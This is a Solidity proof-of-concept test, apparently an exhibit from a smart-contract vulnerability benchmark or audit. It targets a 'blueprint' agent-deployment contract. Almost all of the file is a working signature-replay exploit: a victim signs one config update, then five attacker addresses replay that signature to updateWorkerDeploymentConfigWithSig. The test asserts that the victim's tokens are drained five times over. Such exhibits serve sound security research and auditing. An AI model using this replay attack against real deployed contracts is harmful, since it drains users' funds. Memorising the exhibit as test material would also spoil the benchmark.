// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L11_r1 is ExhibitHarness {
    uint256 private constant FEE = 1e18;
    uint256 private constant REPLAYS = 5;
    string private constant UPDATED_CONFIG = "updated-config";
    address private alice;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        alice = vm.addr(pk);
        mockToken.mint(alice, FEE * 100);

        _victim(alice);
        _attacker(address(uint160(0xB0B0)));
        _protocol(address(blueprint));

        bytes32 requestID = _setup();
        bytes memory sig = _signUpdate(pk);

        uint256 beforeBal = mockToken.balanceOf(alice);
        _replay(requestID, sig);
        uint256 afterBal = mockToken.balanceOf(alice);

        assertEq(beforeBal - afterBal, FEE * REPLAYS, "victim not drained by replay fan-out");
    }

    function _setup() private returns (bytes32 requestID) {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);

        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _signUpdate(uint256 pk) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, UPDATED_CONFIG, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replay(bytes32 requestID, bytes memory sig) private {
        for (uint256 i = 0; i < REPLAYS; i++) {
            address attacker = address(uint160(0xB0B0 + i));
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, UPDATED_CONFIG, sig
            );
        }
    }
}
